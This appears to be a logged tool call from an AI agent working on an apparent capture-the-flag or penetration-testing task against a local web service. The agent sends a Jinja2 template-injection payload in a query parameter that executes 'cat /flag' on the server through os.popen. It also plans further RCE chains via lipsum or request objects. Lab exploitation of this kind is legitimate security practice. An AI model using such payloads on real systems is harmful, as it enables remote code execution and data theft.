# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试lipsum/request等内置对象RCE链","directly_call_identifier":"ssti_config_globals_rce","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type={{config.__class__.__init__.__globals__['os']['popen']('cat /flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"next_movements":[{"id":"auth_ssti_test","op":"doing"}]}
```

